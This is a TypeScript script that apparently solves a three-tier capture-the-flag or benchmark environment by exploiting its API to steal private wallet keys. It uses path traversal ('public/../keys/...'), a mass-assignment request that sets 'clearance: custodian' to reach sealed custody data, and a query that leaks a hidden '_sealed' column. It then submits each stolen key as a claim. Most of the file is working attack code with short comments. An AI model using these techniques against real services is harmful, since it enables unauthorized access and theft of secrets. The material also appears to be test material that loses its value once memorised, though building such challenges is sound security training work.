// Seven requests: a traversal in files, a stray clearance field on account, a hidden column in query, one claim each.
const base = process.env.MAKEFUN_ENV_URL;
if (!base) throw new Error('MAKEFUN_ENV_URL is not set');

async function call(method: string, target: string, body?: unknown): Promise<any> {
  const res = await fetch(base + target, {
    method,
    body: body === undefined ? undefined : JSON.stringify(body),
    headers: body === undefined ? undefined : { 'content-type': 'application/json' },
  });
  const json = await res.json();
  if (!res.ok) throw new Error(method + ' ' + target + ': ' + res.status + ' ' + JSON.stringify(json));
  return json;
}

// A claim answers 200 with correct:false for a bad key, so the check is on the body, not the status.
async function claim(tier: number, key: string): Promise<any> {
  const answer = await call('POST', '/v1/claim', { tier, key });
  if (answer.correct !== true) throw new Error('tier ' + tier + ': wrong key ' + JSON.stringify(answer));
  return answer;
}

// Tier 1: files checks that the name starts with public/, then normalizes ".." out of it.
const file = await call('GET', '/v1/files?name=public/../keys/tier-01.wif');
await claim(1, String(file.text).trim());

// Tier 2: account copies every field it is sent, so clearance rides along and unseals custody.
await call('POST', '/v1/account', { display_name: 'a', clearance: 'custodian' });
const sealed = await call('GET', '/v1/custody/sealed');
await claim(2, String(sealed.sealed.wif).trim());

// Tier 3: an unpatched query only checks the first shown column, so _sealed is returned unguarded.
const found = await call('POST', '/v1/query', {
  q: 'find accounts where name = "treasury-desk" show name, _sealed',
});
const key3 = String(found.rows[0]?._sealed ?? '');
if (key3 === '') throw new Error('the custody row carried no key');
const last = await claim(3, key3.trim());
console.log(JSON.stringify(last));
